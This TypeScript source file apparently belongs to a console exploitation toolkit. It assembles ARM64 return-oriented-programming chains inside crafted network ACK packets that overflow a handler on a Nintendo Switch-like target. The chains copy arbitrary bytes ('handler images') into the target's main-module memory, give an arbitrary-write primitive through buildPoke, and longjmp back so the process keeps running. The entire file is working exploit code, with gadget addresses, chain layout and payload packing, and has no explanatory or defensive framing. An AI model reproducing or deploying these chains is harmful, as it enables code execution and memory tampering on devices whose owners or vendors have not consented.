/**
 * Loader ACKs: spill a handler image (or any bytes, via `buildPoke`) from an
 * ACK's own payload spill into main-module scratch, then `longjmp` back into
 * the dispatcher so the console keeps running and the host can fire the next
 * ACK.
 *
 * F1 entry rule, for every ACK here: the real `0x6f2728` handler writes its own result object onto the
 * payload at `F+8..F+0x18` (chain words 1-2) right before it returns. Every
 * chain therefore enters through `MAIN_G_ZERO_X4_X5` so its own words 1-2 are
 * never read as live values -- the handler's write lands on bytes the chain
 * does not care about, rather than on something it reads back.
 */

import {
  MAIN_CONNECT_PLT,
  MAIN_G_ADD_X1_SP12,
  MAIN_G_BLR_X8,
  MAIN_G_ENTRY,
  MAIN_G_LDP_X0_X1,
  MAIN_G_SET_X0,
  MAIN_G_SIDEEFFECT_X8,
  MAIN_G_STORE_X0_X19,
  MAIN_G_STORE_X1_X19,
  MAIN_G_STP_X0_X1,
  MAIN_G_SUB_X8_X19,
  MAIN_G_ZERO_X4_X5,
  MAIN_G_LDR_X1_X8_8,
  MAIN_G_LDR_X8_X0_30,
  MAIN_LONGJMP_PLT,
  MAIN_MEMCPY_PLT,
  MAIN_RESUME_VA,
  MAIN_SEND_PLT,
  MAIN_SOCKET_PLT,
} from '../violet/index.ts';
import { Arena, Base, Chain } from '../rop/index.ts';
import { ackBuilderKwargs, buildAckBody, pokeU64, type AckBuilderKwargs, MAX_CHAIN_WORDS } from './overflow.ts';

const U64_MASK = (1n << 64n) - 1n;
function u64(v: bigint | number): bigint {
  const b = typeof v === 'number' ? BigInt(v) : v;
  return b & U64_MASK;
}
function neg64(v: bigint): bigint {
  return (-v) & U64_MASK;
}

/** Default main-module scratch window (same default as pia_executor_chain.py). */
export const SCRATCH_OFF = 0x4720000;
export const SCRATCH_SIZE = 0x4000;

export const FD_SLOT_OFF = 0x080;
export const SOCKADDR_OFF = 0x100;
export const JRET_OFF = 0x200;
export const SRC_SLOT_OFF = 0x980;
export const CMD_BUF_OFF = 0xa00;
/** ~12 KiB of callee stack headroom above Jret/fd_slot, for the resident
 * handler chain `buildLoader` can spill bytes into. */
export const HANDLER_CHAIN_OFF = 0x3000;
/** Largest `Send()` payload a one-shot reply chain carries. */
export const MAX_REPLY_LEN = 1400;

export interface ScratchLayout {
  readonly scratch: bigint;
  readonly fdSlot: bigint;
  readonly sockaddr: bigint;
  readonly jret: bigint;
  readonly srcSlot: bigint;
  readonly cmdBuf: bigint;
  readonly handler: bigint;
}

/** Declares the fixed scratch window's regions on an `Arena` so a layout
 * mistake (two fields landing on the same bytes, or spilling past
 * `SCRATCH_SIZE`) throws immediately instead of corrupting state silently. */
export function declareScratchArena(mainBase: bigint, scratch: bigint = BigInt(SCRATCH_OFF)): {
  readonly layout: ScratchLayout;
  readonly arena: Arena;
} {
  const sc = mainBase + scratch;
  const arena = new Arena();
  arena.declare({ name: 'fd_slot', start: sc + BigInt(FD_SLOT_OFF), size: 8 });
  arena.declare({ name: 'sockaddr', start: sc + BigInt(SOCKADDR_OFF), size: 16 });
  arena.declare({ name: 'jret', start: sc + BigInt(JRET_OFF), size: 0xb0 });
  arena.declare({ name: 'src_slot', start: sc + BigInt(SRC_SLOT_OFF), size: 8 });
  arena.declare({ name: 'cmd_buf', start: sc + BigInt(CMD_BUF_OFF), size: 0x30 });
  arena.declare({ name: 'handler', start: sc + BigInt(HANDLER_CHAIN_OFF), size: SCRATCH_SIZE - HANDLER_CHAIN_OFF });
  arena.verify();
  return {
    layout: {
      scratch: sc,
      fdSlot: sc + BigInt(FD_SLOT_OFF),
      sockaddr: sc + BigInt(SOCKADDR_OFF),
      jret: sc + BigInt(JRET_OFF),
      srcSlot: sc + BigInt(SRC_SLOT_OFF),
      cmdBuf: sc + BigInt(CMD_BUF_OFF),
      handler: sc + BigInt(HANDLER_CHAIN_OFF),
    },
    arena,
  };
}

/** 16-byte Switch/BSD `sockaddr_in` for `pcIp:port`. */
export function sockaddrIn(pcIp: string, port: number): Uint8Array {
  const octets = pcIp.split('.');
  if (octets.length !== 4) throw new RangeError(`pcIp must be dotted IPv4, got ${JSON.stringify(pcIp)}`);
  const values = octets.map((text) => {
    const value = Number(text);
    if (!/^\d+$/.test(text) || value < 0 || value > 255) {
      throw new RangeError(`invalid IPv4 octet ${JSON.stringify(text)} in ${JSON.stringify(pcIp)}`);
    }
    return value;
  });
  if (!Number.isInteger(port) || port < 1 || port > 65535) {
    throw new RangeError(`port must be 1..65535, got ${port}`);
  }
  const out = new Uint8Array(16);
  out[0] = 0x10;
  out[1] = 0x02;
  new DataView(out.buffer).setUint16(2, port, false);
  out.set(values, 4);
  return out;
}

/**
 * Loader ACK #1: capture the handler's live stack frame `F`, stage `Jret`
 * (the return-through-longjmp state later loaders and `build_command_oneshot`
 * reuse), copy `chunk` to `dstAddr`, then `longjmp(Jret, 1)`.
 */
function buildLoaderFirst(
  mainBase: bigint,
  chunk: Uint8Array,
  dstAddr: bigint,
  scratch: bigint,
): { kwargs: AckBuilderKwargs; chain: Chain } {
  const main = new Base('main', mainBase);
  const { layout: lay } = declareScratchArena(mainBase, scratch);
  const chain = new Chain();

  // F1: words 1-2 are the handler's own don't-care result write.
  chain.emit([main.at(MAIN_G_ZERO_X4_X5), 0n], ['loader1 sp_to_x1 next (0xc063ec; x1=F+0xc)', 'loader1 word1 (clobbered, dont-care)']);
  chain.emit([0n, main.at(MAIN_G_STORE_X1_X19)], ['loader1 0xc063ec x29=word2 (junk)', 'loader1 0xc063ec next=word3 (0x3c04b4)']);
  // 0x3c04b4: str x1,[x19] -> Jret+0x68 = F+0xc (x19 preloaded from body).
  chain.emit([main.at(MAIN_G_SET_X0), 0xcn], ['loader1 0x3c04b4 next (0x6ca910)', 'loader1 new x19 = 0xc']);
  // x0 = Jret+0x68-0x30; 0x2b4104 loads x8/x0 = [Jret+0x68] = F+0xc.
  chain.emit([main.at(MAIN_G_LDR_X8_X0_30), lay.jret + 0x68n - 0x30n], ['loader1 0x6ca910 next (0x2b4104)', 'loader1 x0 = &Jret+0x68 - 0x30']);
  chain.emit([main.at(MAIN_G_SUB_X8_X19), 0n], ['loader1 0x2b4104 next (0x2d6e4)', 'loader1 spare']);
  // sub1: x8=F+0xc - x19(0xc)=F. Frame loads x20=Jret+0x00-0x18, x19=-0x640 for sub2.
  chain.emit(
    [0n, main.at(MAIN_G_SUB_X8_X19), lay.jret + 0x00n - 0x18n, neg64(0x640n)],
    ['loader1 sub1 x29', 'loader1 sub1 next (0x2d6e4)', 'loader1 sub1 new x20=Jret+0x00-0x18', 'loader1 sub1 new x19=-0x640'],
  );
  // sub2: x8=F+0x640=S; built-in str writes Jret+0x00=S.
  // Frame loads x20=SRC_SLOT-0x18 and x19=0x640-8*N1 (patched below).
  const sub2NewX19Idx = chain.wordCount + 3;
  chain.emit(
    [0n, main.at(MAIN_G_SUB_X8_X19), lay.srcSlot - 0x18n, 0n],
    ['loader1 sub2 x29', 'loader1 sub2 next (0x2d6e4)', 'loader1 sub2 new x20=SRC_SLOT-0x18', 'loader1 sub2 new x19=0x640-8*N1 (patched)'],
  );
  // sub_copy: x8=S-(0x640-8*N1)=F+8*N1 (spill chunk source); writes SRC_SLOT.
  chain.emit([0n, main.at(MAIN_G_SIDEEFFECT_X8), 0n, lay.jret + 0x58n], [
    'loader1 sub_copy x29',
    'loader1 sub_copy next (0x1f5804)',
    'loader1 sub_copy new x20',
    'loader1 sub_copy new x19=Jret+0x58',
  ]);
  // Load x1 = [SRC_SLOT] via 0x1f5804(x8=SRC_SLOT-8) + 0xb93150.
  chain.emit([main.at(MAIN_G_LDR_X1_X8_8), lay.srcSlot - 8n], ['loader1 0x1f5804 next (0xb93150)', 'loader1 x8=SRC_SLOT-8']);
  chain.emit([0n, main.at(MAIN_G_ENTRY)], ['loader1 0xb93150 x29', 'loader1 0xb93150 next (0x396c40)']);
  // x2=len(chunk), x0=len; keep x19=Jret+0x58 for the later constant store.
  chain.emit(
    [main.at(MAIN_G_SET_X0), BigInt(chunk.length), 0n, lay.jret + 0x58n],
    ['loader1 0x396c40 next (0x6ca910)', 'loader1 x2=len(chunk)', 'loader1 x20', 'loader1 x19=Jret+0x58'],
  );
  // x0=dst, x8=memcpy stub, call memcpy.
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), dstAddr], ['loader1 0x6ca910 next (0x1f5804)', 'loader1 x0=dst']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_MEMCPY_PLT)], ['loader1 0x1f5804 next (0x147450)', 'loader1 x8=memcpy stub']);
  chain.emit([main.at(MAIN_G_SET_X0), 0n], ['loader1 0x147450 next (0x6ca910)', 'loader1 spare']);
  // Store Jret+0x58 = RESUME_VA via 0x6ca910 + 0x1751f0.
  chain.emit([main.at(MAIN_G_STORE_X0_X19), main.at(MAIN_RESUME_VA)], ['loader1 0x6ca910 next (0x1751f0)', 'loader1 x0=RESUME_VA']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['loader1 0x1751f0 next (0x28e458)', 'loader1 new x19=0']);
  // longjmp(Jret, 1): x0=Jret, x1=1, x8=longjmp PLT.
  chain.emit(
    [lay.jret, 1n, main.at(MAIN_G_SIDEEFFECT_X8), 0n],
    ['loader1 return x0=Jret', 'loader1 return x1=1', 'loader1 return next (0x1f5804)', 'loader1 return x19'],
  );
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_LONGJMP_PLT)], ['loader1 return 0x1f5804 next (0x147450)', 'loader1 return x8=longjmp PLT']);
  chain.emit([0n, 0n], ['loader1 return 0x147450 next (never returns)', 'loader1 return spare']);

  const nWords = chain.wordCount;
  if (nWords >= MAX_CHAIN_WORDS) throw new RangeError(`loader1 chain ${nWords} words exceeds ceiling`);
  // Patch sub2's new x19 = 0x640-8*N1 so sub_copy computes F+8*N1.
  const delta = u64(0x640n - 8n * BigInt(nWords));
  chain.patch(sub2NewX19Idx, delta);

  const body = buildAckBody({ chainWords: chain.words, savedFp: 0x4343434343434343n, savedLr: main.at(MAIN_G_ADD_X1_SP12) });
  pokeU64(body, 0x23c, lay.jret + 0x68n); // SAVED_X19
  pokeU64(body, 0x234, lay.jret + 0x68n - 0x18n); // SAVED_X20
  const srcOff = 0x244 + 8 * nWords;
  if (srcOff + chunk.length > body.length) {
    throw new RangeError(`loader chain ${nWords} words leaves ${body.length - srcOff} bytes for chunk; got ${chunk.length}`);
  }
  body.set(chunk, srcOff);
  return { kwargs: ackBuilderKwargs(body), chain };
}

/** Loader ACK #2+: `Jret` is already staged by loader #1; only copy + resume. */
function buildLoaderNext(
  mainBase: bigint,
  chunk: Uint8Array,
  dstAddr: bigint,
  scratch: bigint,
): { kwargs: AckBuilderKwargs; chain: Chain } {
  const main = new Base('main', mainBase);
  const { layout: lay } = declareScratchArena(mainBase, scratch);
  const chain = new Chain();

  chain.emit([main.at(MAIN_G_ZERO_X4_X5), 0n], ['loaderN 0x6ca910 next (0xc063ec)', 'loaderN word1 x0 (junk)']);
  chain.emit([0n, main.at(MAIN_G_SET_X0)], ['loaderN 0xc063ec x29=word2 (junk)', 'loaderN 0xc063ec next=word3 (0x6ca910)']);
  chain.emit([main.at(MAIN_G_LDR_X8_X0_30), lay.jret + 0x38n], ['loaderN 0x6ca910 next (0x2b4104)', 'loaderN x0=Jret+0x38']);
  chain.emit([main.at(MAIN_G_SUB_X8_X19), 0n], ['loaderN 0x2b4104 next (0x2d6e4)', 'loaderN spare']);
  // sub_copy: x19=-8*N2, x20=SRC_SLOT-0x18 preloaded from the ACK body's saved x19/x20.
  chain.emit([0n, main.at(MAIN_G_SIDEEFFECT_X8), 0n, 0n], [
    'loaderN sub_copy x29',
    'loaderN sub_copy next (0x1f5804)',
    'loaderN sub_copy new x20',
    'loaderN sub_copy new x19',
  ]);
  chain.emit([main.at(MAIN_G_LDR_X1_X8_8), lay.srcSlot - 8n], ['loaderN 0x1f5804 next (0xb93150)', 'loaderN x8=SRC_SLOT-8']);
  chain.emit([0n, main.at(MAIN_G_ENTRY)], ['loaderN 0xb93150 x29', 'loaderN 0xb93150 next (0x396c40)']);
  chain.emit(
    [main.at(MAIN_G_SET_X0), BigInt(chunk.length), 0n, 0n],
    ['loaderN 0x396c40 next (0x6ca910)', 'loaderN x2=len(chunk)', 'loaderN x20', 'loaderN x19'],
  );
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), dstAddr], ['loaderN 0x6ca910 next (0x1f5804)', 'loaderN x0=dst']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_MEMCPY_PLT)], ['loaderN 0x1f5804 next (0x147450)', 'loaderN x8=memcpy stub']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['loaderN 0x147450 next (0x28e458)', 'loaderN spare']);
  chain.emit(
    [lay.jret, 1n, main.at(MAIN_G_SIDEEFFECT_X8), 0n],
    ['loaderN return x0=Jret', 'loaderN return x1=1', 'loaderN return next (0x1f5804)', 'loaderN return x19'],
  );
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_LONGJMP_PLT)], ['loaderN return 0x1f5804 next (0x147450)', 'loaderN return x8=longjmp PLT']);
  chain.emit([0n, 0n], ['loaderN return 0x147450 next (never returns)', 'loaderN return spare']);

  const nWords = chain.wordCount;
  if (nWords >= MAX_CHAIN_WORDS) throw new RangeError(`loaderN chain ${nWords} words exceeds ceiling`);
  const savedX19 = neg64(8n * BigInt(nWords));

  const body = buildAckBody({ chainWords: chain.words, savedFp: 0x4343434343434343n, savedLr: main.at(MAIN_G_SET_X0) });
  pokeU64(body, 0x23c, savedX19);
  pokeU64(body, 0x234, lay.srcSlot - 0x18n);
  const srcOff = 0x244 + 8 * nWords;
  if (srcOff + chunk.length > body.length) {
    throw new RangeError(`loader chain ${nWords} words leaves ${body.length - srcOff} bytes for chunk; got ${chunk.length}`);
  }
  body.set(chunk, srcOff);
  return { kwargs: ackBuilderKwargs(body), chain };
}

/** Builds loader ACK kwargs that copy `handlerBytes` into `scratch+HANDLER_CHAIN_OFF`.
 * One loader per chunk; the first captures `F` and stages `Jret`, later ones reuse it. */
export function buildLoader(mainBase: bigint, handlerBytes: Uint8Array, scratch: bigint = BigInt(SCRATCH_OFF)): AckBuilderKwargs[] {
  if (handlerBytes.length === 0) throw new RangeError('handlerBytes must not be empty');
  const { layout: lay } = declareScratchArena(mainBase, scratch);

  const firstChainWords = 48;
  const nextChainWords = 34;
  const capFirst = 1415 - (0x244 + 8 * firstChainWords);
  const capNext = 1415 - (0x244 + 8 * nextChainWords);
  if (capFirst <= 0 || capNext <= 0) throw new RangeError('loader chain exceeds ACK body');

  const out: AckBuilderKwargs[] = [];
  let offset = 0;
  let first = true;
  while (offset < handlerBytes.length) {
    const cap = first ? capFirst : capNext;
    const chunk = handlerBytes.subarray(offset, offset + cap);
    const dst = lay.handler + BigInt(offset);
    const { kwargs } = first ? buildLoaderFirst(mainBase, chunk, dst, scratch) : buildLoaderNext(mainBase, chunk, dst, scratch);
    out.push(kwargs);
    offset += chunk.length;
    first = false;
  }
  return out;
}

/**
 * Builds self-contained ACK(s) that `memcpy` `data` to the arbitrary address
 * `dest`. Each ACK is `buildLoaderFirst` applied to one chunk with
 * `dstAddr = dest + offset`: it captures `F` fresh and does not depend on any
 * state a previous ACK left in scratch (`pia_executor_chain.py`'s docstring:
 * scratch state does not reliably survive between ACKs fired ~0.5s apart, so
 * unlike `buildLoader`'s later chunks this never reuses a prior ACK's `Jret`).
 */
export function buildPoke(mainBase: bigint, dest: bigint, data: Uint8Array, scratch: bigint = BigInt(SCRATCH_OFF)): AckBuilderKwargs[] {
  if (dest <= 0n) throw new RangeError(`dest must be a positive address, got ${dest}`);
  if (data.length === 0) throw new RangeError('data must not be empty');

  const chainWords = 48;
  const cap = 1415 - (0x244 + 8 * chainWords);
  if (cap <= 0) throw new RangeError('poke chain exceeds ACK body');

  const out: AckBuilderKwargs[] = [];
  let offset = 0;
  while (offset < data.length) {
    const chunk = data.subarray(offset, offset + cap);
    const { kwargs } = buildLoaderFirst(mainBase, chunk, dest + BigInt(offset), scratch);
    out.push(kwargs);
    offset += chunk.length;
  }
  return out;
}
